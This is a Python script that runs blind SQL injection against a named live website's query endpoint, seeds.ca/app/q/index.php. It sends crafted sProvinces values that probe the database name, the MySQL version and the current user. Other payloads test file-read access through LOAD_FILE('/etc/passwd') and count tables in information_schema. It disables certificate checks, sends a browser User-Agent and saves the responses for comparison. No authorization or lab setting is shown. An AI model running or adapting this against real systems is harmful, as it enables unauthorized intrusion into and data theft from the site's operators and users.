import json,sys,time,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "L"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(v,timeout=40):
    d={"qcmd":"srcSources","qfmt":"json","sProvinces":v}
    t=time.time()
    try: r=S.post(B,data=d,timeout=timeout,verify=False)
    except Exception as e: return {"err":str(e)[:100]}
    return {"s":r.status_code,"len":len(r.text),"dt":round(time.time()-t,2),"body":r.text[:400]}
T={
"L":[("FALSE","ON') OR ('1'='2"),
     ("TRUE","ON') OR ('1'='1"),
     ("dbchar","ON') OR (SUBSTRING(database(),1,1)='s"),
     ("dbchar2","ON') OR (SUBSTRING(database(),1,2)='se"),
     ("ver","ON') OR (SUBSTRING(@@version,1,1)='8"),
     ("ver5","ON') OR (SUBSTRING(@@version,1,1)='5"),
     ("usr","ON') OR (SUBSTRING(user(),1,4)='seed"),
     ("filepriv","ON') OR (LOAD_FILE('/etc/passwd') IS NOT NULL"),
     ("tbl_seeds","ON') OR ((SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='seeds')>0"),
     ("tbl_config","ON') OR ((SELECT COUNT(*) FROM information_schema.tables WHERE table_name LIKE '%config%')>0"),
     ("ntables","ON') OR ((SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database())>50)")],
}
out={"slice":sl,"res":{}}
for tag,v in T[sl]:
    rec=call(v); out["res"][tag]={"v":v,**rec}
    log("REQ",tag,rec.get("s"),rec.get("len"),"dt",rec.get("dt"),"|",(rec.get("body") or rec.get("err"))[:90].replace("\n"," "))
json.dump(out,open("seeds8_out_%s.json"%sl,"w"),indent=1); log("DONE")
